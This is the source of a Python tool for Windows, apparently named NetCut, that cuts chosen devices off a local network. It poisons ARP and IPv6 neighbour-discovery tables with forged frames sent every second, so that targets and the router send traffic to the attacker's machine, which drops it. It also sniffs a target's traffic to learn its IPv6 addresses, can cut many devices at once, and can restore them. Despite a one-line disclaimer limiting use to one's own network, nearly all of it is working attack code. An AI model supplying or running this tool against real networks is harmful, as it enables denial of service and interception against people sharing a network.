"""
NetCut — cut a device's internet on YOUR OWN LAN. NO extra hardware.

How it works (the classic ARP technique, same as the NetCut app):
your laptop is connected to the network like everyone else, so it
can send normal LAN frames — no monitor mode, no injection adapter.
It tells the target device "the router is at MY address" and tells
the router "the target is at MY address", then simply does not
forward anything. The target stays connected to the WiFi but its
internet dies. Stopping re-sends the true addresses and the target
comes back within seconds.

Needs: Npcap (free software) + scapy — because Windows only lets
programs send raw LAN frames through Npcap. Still zero hardware.

Use it only on your own network / devices you own.
"""

import re
import subprocess
import threading
import time


def parse_default_gateway(ipconfig_text):
    """
    Pull the default gateway IPv4 out of `ipconfig` output.

    Windows quirk: when IPv6 is on, the gateway line shows the IPv6
    address first and the IPv4 gateway sits alone on the next,
    indented line — so look at the following lines too, stopping at
    the next labelled field (the ones with ' . . . :' dots).
    """
    lines = ipconfig_text.splitlines()
    for i, line in enumerate(lines):
        if "default gateway" not in line.lower():
            continue
        for cand in [line] + lines[i + 1:i + 4]:
            if cand is not line and " . . ." in cand:
                break
            m = re.search(r"(\d+\.\d+\.\d+\.\d+)", cand)
            if m:
                return m.group(1)
    return None


def parse_route_gateway(route_text):
    """Fallback: the 0.0.0.0 row of `route print -4`."""
    for line in route_text.splitlines():
        parts = line.split()
        if (len(parts) >= 3 and parts[0] == "0.0.0.0"
                and parts[1] == "0.0.0.0"
                and re.fullmatch(r"\d+\.\d+\.\d+\.\d+", parts[2])):
            return parts[2]
    return None


def default_gateway():
    out = subprocess.run(["ipconfig"], capture_output=True, text=True,
                         timeout=15)
    gw = parse_default_gateway(out.stdout or "")
    if gw:
        return gw
    out = subprocess.run(["route", "print", "-4"], capture_output=True,
                         text=True, timeout=15)
    return parse_route_gateway(out.stdout or "")


def my_ip_and_mac_for(target_ip):
    """
    This machine's interface/IP/MAC on the route to target_ip.
    Returns the scapy interface OBJECT (not just a name) — on
    Windows, sendp with a plain name can silently send nowhere.
    """
    from scapy.all import conf, get_if_hwaddr
    route = conf.route.route(target_ip)
    iface, src_ip = route[0], route[1]
    mac = None
    try:
        mac = get_if_hwaddr(iface)
    except Exception:
        pass
    if not mac or mac == "00:00:00:00:00:00":
        mac = None
        try:
            from scapy.arch.windows import get_windows_if_list
            for i in get_windows_if_list():
                ips = i.get("ips") or []
                if src_ip in ips and i.get("mac"):
                    mac = i["mac"]
                    iface = i.get("name") or iface
                    break
        except Exception:
            pass
    return iface, src_ip, mac


def mac_of(ip):
    """Resolve a LAN IP to a MAC via ping + ARP table."""
    subprocess.run(["ping", "-n", "1", "-w", "800", ip],
                   capture_output=True, timeout=5)
    out = subprocess.run(["arp", "-a", ip], capture_output=True,
                         text=True, timeout=10)
    m = re.search(r"([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})",
                  out.stdout or "")
    return m.group(1).replace("-", ":").upper() if m else None


# ---------------- IPv6 (the second road) ----------------
# ARP only guards IPv4. Networks with IPv6 (most modern ones) give
# phones a second road that bypasses an IPv4 cut completely, so the
# cut also poisons IPv6 neighbour discovery (NDP) the same way.

def parse_ipv6_neighbors(text):
    """Rows of `netsh interface ipv6 show neighbors`:
    -> [(ipv6, MAC, type)]"""
    rows = []
    for line in (text or "").splitlines():
        m = re.match(
            r"\s*([0-9a-fA-F]{0,4}(?::[0-9a-fA-F]{0,4}){2,})\s+"
            r"([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})\s+(\w+)", line)
        if m:
            rows.append((m.group(1).lower(),
                         m.group(2).replace("-", ":").upper(),
                         m.group(3)))
    return rows


def parse_link_local(ipconfig_text):
    """This machine's fe80:: address out of `ipconfig` output."""
    m = re.search(r"Link-local IPv6 Address[^:]*:\s*(fe80::[0-9a-fA-F:]+)",
                  ipconfig_text or "")
    return m.group(1) if m else None


def parse_link_local_zone(ipconfig_text):
    """The %zone (interface index) after the fe80:: address."""
    m = re.search(r"Link-local IPv6 Address[^:]*:\s*fe80::[0-9a-fA-F:]+%(\d+)",
                  ipconfig_text or "")
    return m.group(1) if m else None


def sniff_ipv6_for(target_mac, iface, seconds=20, log=print):
    """
    Learn a device's IPv6 addresses by LISTENING to its own
    traffic. Phones constantly chatter (router solicitations,
    neighbour discovery, app keep-alives), so within seconds the
    wire itself reveals what the neighbour table didn't know.
    Returns (global_addrs, link_local_or_None).
    """
    from scapy.all import Ether, IPv6, sniff
    target_mac = target_mac.lower()
    found = {"globals": [], "ll": None}

    def grab(pkt):
        if not (pkt.haslayer(Ether) and pkt.haslayer(IPv6)):
            return
        if pkt[Ether].src.lower() != target_mac:
            return
        src = pkt[IPv6].src
        if src.startswith("fe80::"):
            found["ll"] = src
        elif not src.startswith("ff"):
            if src not in found["globals"]:
                found["globals"].append(src)
        return bool(found["globals"])

    try:
        sniff(iface=iface, timeout=seconds, store=False,
              stop_filter=grab, prn=grab)
    except Exception as e:
        log(f"[!] IPv6 listening failed ({e})")
    return found["globals"], found["ll"]


def _neighbor_rows():
    out = subprocess.run(["netsh", "interface", "ipv6", "show",
                          "neighbors"], capture_output=True, text=True,
                         timeout=15)
    return parse_ipv6_neighbors(out.stdout or "")


def ipv6_context(target_mac, gateway_mac, log=print):
    """
    Everything needed to poison IPv6 for one target, or None:
    {my_ll, gw_v6, tgt_v6, tgt_ll}

    The neighbour table only lists devices this PC has already
    spoken IPv6 with — usually almost empty. So first PROBE: ping
    the all-nodes multicast address; every IPv6 device answers and
    lands in the table. Then read it again.
    """
    cfg = subprocess.run(["ipconfig"], capture_output=True, text=True,
                         timeout=15)
    cfg_text = cfg.stdout or ""
    my_ll = parse_link_local(cfg_text)
    zone = parse_link_local_zone(cfg_text)
    if not my_ll:
        return None

    def find(rows):
        gw = next((r for r in rows if r[1] == gateway_mac
                   and r[0].startswith("fe80::")), None)
        if not gw:
            gw = next((r for r in rows if r[2].lower() == "router"
                       and r[0].startswith("fe80::")), None)
        tgt_globals = [r[0] for r in rows if r[1] == target_mac
                       and not r[0].startswith(("fe80::", "ff"))]
        tgt_ll = next((r[0] for r in rows if r[1] == target_mac
                       and r[0].startswith("fe80::")), None)
        return gw, tgt_globals, tgt_ll

    gw, tgt_globals, tgt_ll = find(_neighbor_rows())
    if not (gw and tgt_globals) and zone:
        try:
            subprocess.run(["ping", "-6", "-n", "2", "-w", "800",
                            f"ff02::1%{zone}"],
                           capture_output=True, timeout=8)
        except Exception:
            pass
        if gw:
            try:
                subprocess.run(["ping", "-6", "-n", "1", "-w", "800",
                                f"{gw[0]}%{zone}"],
                               capture_output=True, timeout=5)
            except Exception:
                pass
        time.sleep(1)
        gw, tgt_globals, tgt_ll = find(_neighbor_rows())
    if not (gw and tgt_globals):
        return None
    return {"my_ll": my_ll, "gw_v6": gw[0], "tgt_v6": tgt_globals[0],
            "tgt_ll": tgt_ll or tgt_globals[0]}


class NetCutSession:
    """
    Cut MANY devices at once. One session, one poison loop:

        s = NetCutSession()
        s.add("192.168.1.72")      # cut this device
        s.add("192.168.1.73")      # and this one too
        s.remove("192.168.1.72")   # give that one back
        s.restore_all()            # give everyone back
    """

    def __init__(self, log=print):
        self.log = log
        self._targets = {}          # ip -> mac
        self._lock = threading.Lock()
        self._running = False
        self._ctx = None            # (gateway_ip, gateway_mac, iface, my_mac)

    @property
    def targets(self):
        with self._lock:
            return sorted(self._targets)

    def _context(self, any_ip):
        if self._ctx:
            return self._ctx
        gateway_ip = default_gateway()
        if not gateway_ip:
            raise RuntimeError("could not find the default gateway "
                               "(are you connected to the network?)")
        iface, _src_ip, my_mac = my_ip_and_mac_for(any_ip)
        gateway_mac = mac_of(gateway_ip)
        if not gateway_mac:
            raise RuntimeError("could not resolve the gateway MAC "
                               "address on the LAN")
        self._ctx = (gateway_ip, gateway_mac, iface, my_mac)
        return self._ctx

    def add(self, target_ip):
        from scapy.all import ARP, Ether, sendp  # noqa: F401
        gateway_ip, gateway_mac, _if, _mm = self._context(target_ip)
        target_mac = mac_of(target_ip)
        if not target_mac:
            raise RuntimeError(f"could not resolve {target_ip}'s MAC "
                               "address (is it awake on the LAN?)")
        # Second road: IPv6. First the neighbour table (+ multicast
        # knock); if the device stays invisible there, LISTEN to
        # its own traffic and learn the addresses from the wire.
        v6 = None
        try:
            v6 = ipv6_context(target_mac, gateway_mac, self.log)
        except Exception:
            v6 = None
        if not v6:
            try:
                _gi, _gm, iface, _mm = self._ctx
                self.log("[*] Hunting the device's IPv6 by listening "
                         "(up to 20s — keep the device active)…")
                globals_, ll = sniff_ipv6_for(target_mac, iface,
                                              log=self.log)
                if globals_:
                    cfg = subprocess.run(["ipconfig"],
                                         capture_output=True, text=True,
                                         timeout=15)
                    my_ll = parse_link_local(cfg.stdout or "")
                    rows = _neighbor_rows()
                    gw = next((r for r in rows
                               if r[1] == gateway_mac
                               and r[0].startswith("fe80::")), None)
                    if not gw:
                        gw = next((r for r in rows
                                   if r[2].lower() == "router"
                                   and r[0].startswith("fe80::")), None)
                    if my_ll and gw:
                        v6 = {"my_ll": my_ll, "gw_v6": gw[0],
                              "tgt_v6": globals_[0],
                              "tgt_ll": ll or globals_[0]}
                        self.log(f"[*] Found it by listening: "
                                 f"{globals_[0]}")
            except Exception:
                v6 = None
        with self._lock:
            self._targets[target_ip] = {"mac": target_mac, "v6": v6}
            first = not self._running
            self._running = True
        self.log(f"[*] NetCut ON for {target_ip} ({target_mac}) via "
                 f"gateway {gateway_ip} — no monitor hardware involved")
        self.log("[*] IPv6 road also blocked for this device"
                 if v6 else
                 "[!] No IPv6 found for this device (IPv4 cut only)")
        if first:
            threading.Thread(target=self._loop, daemon=True).start()
            threading.Thread(target=self._verify, daemon=True).start()

    def _verify(self):
        """
        Prove the poison is actually LEAVING this laptop: listen for
        our own frames for 3 seconds. If none are seen, the frames
        are dying inside the PC (Npcap often needs the app run as
        administrator) — say so instead of pretending.
        """
        try:
            from scapy.all import ARP, Ether, sniff
            _gw_ip, _gw_mac, iface, my_mac = self._ctx
            pkts = sniff(
                iface=iface, timeout=3, store=True,
                lfilter=lambda p: p.haslayer(ARP)
                and p[Ether].src.lower() == str(my_mac).lower())
            if pkts:
                self.log(f"[*] Verified: poison is leaving this "
                         f"laptop ({len(pkts)} frames seen)")
            else:
                self.log("[!] WARNING: poison frames NOT seen leaving "
                         "this laptop. Close the app and reopen it "
                         "with right-click -> Run as administrator "
                         "(Npcap often needs that).")
        except Exception as e:
            self.log(f"[!] Could not verify sending ({e})")

    def _na_frame(self, dst_mac, my_mac, src_v6, dst_v6, claim_v6,
                  claim_mac):
        from scapy.all import (Ether, IPv6, ICMPv6ND_NA,
                               ICMPv6NDOptDstLLAddr)
        return (Ether(dst=dst_mac, src=my_mac)
                / IPv6(src=src_v6, dst=dst_v6)
                / ICMPv6ND_NA(tgt=claim_v6, R=0, S=0, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=claim_mac))

    def _loop(self):
        from scapy.all import ARP, Ether, sendp
        while True:
            with self._lock:
                items = list(self._targets.items())
                if not items:
                    self._running = False
                    return
            gateway_ip, gateway_mac, iface, my_mac = self._ctx
            frames = []
            for tip, info in items:
                tmac = info["mac"]
                # Replies (op=2): the classic poison.
                frames.append(Ether(dst=tmac, src=my_mac) / ARP(
                    op=2, psrc=gateway_ip, hwsrc=my_mac,
                    pdst=tip, hwdst=tmac))
                frames.append(Ether(dst=gateway_mac, src=my_mac) / ARP(
                    op=2, psrc=tip, hwsrc=my_mac,
                    pdst=gateway_ip, hwdst=gateway_mac))
                # Requests (op=1): some devices only update their
                # tables from requests — send those too.
                frames.append(Ether(dst=tmac, src=my_mac) / ARP(
                    op=1, psrc=gateway_ip, hwsrc=my_mac,
                    pdst=tip, hwdst="00:00:00:00:00:00"))
                # Broadcast announcement: catches stacks that only
                # listen to broadcasts.
                frames.append(Ether(dst="ff:ff:ff:ff:ff:ff",
                                    src=my_mac) / ARP(
                    op=2, psrc=gateway_ip, hwsrc=my_mac,
                    pdst=gateway_ip, hwdst="ff:ff:ff:ff:ff:ff"))
                v6 = info.get("v6")
                if v6:
                    frames.append(self._na_frame(
                        tmac, my_mac, v6["my_ll"], v6["tgt_ll"],
                        v6["gw_v6"], my_mac))
                    frames.append(self._na_frame(
                        gateway_mac, my_mac, v6["my_ll"], v6["gw_v6"],
                        v6["tgt_v6"], my_mac))
            sendp(frames, iface=iface, verbose=False)
            time.sleep(1)

    def _restore(self, target_ip, info):
        from scapy.all import ARP, Ether, sendp
        gateway_ip, gateway_mac, iface, _mm = self._ctx
        target_mac = info["mac"]
        frames = [
            Ether(dst=target_mac, src=gateway_mac) / ARP(
                op=2, psrc=gateway_ip, hwsrc=gateway_mac,
                pdst=target_ip, hwdst=target_mac),
            Ether(dst=gateway_mac, src=target_mac) / ARP(
                op=2, psrc=target_ip, hwsrc=target_mac,
                pdst=gateway_ip, hwdst=gateway_mac),
        ]
        v6 = info.get("v6")
        if v6:
            frames.append(self._na_frame(
                target_mac, gateway_mac, v6["gw_v6"], v6["tgt_ll"],
                v6["gw_v6"], gateway_mac))
            frames.append(self._na_frame(
                gateway_mac, target_mac, v6["tgt_v6"], v6["gw_v6"],
                v6["tgt_v6"], target_mac))
        for _ in range(3):
            sendp(frames, iface=iface, verbose=False)
            time.sleep(0.3)

    def remove(self, target_ip):
        with self._lock:
            info = self._targets.pop(target_ip, None)
        if info and self._ctx:
            self._restore(target_ip, info)
        self.log(f"[*] NetCut OFF for {target_ip} — restored")

    def restore_all(self):
        for ip in self.targets:
            self.remove(ip)


def start_cut(target_ip, log=print):
    """Single-target convenience wrapper around NetCutSession."""
    try:
        import scapy  # noqa: F401
    except ImportError as e:
        raise RuntimeError("scapy is not installed — run: "
                           "pip install -r requirements.txt") from e
    session = NetCutSession(log=log)
    session.add(target_ip)
    return session.restore_all
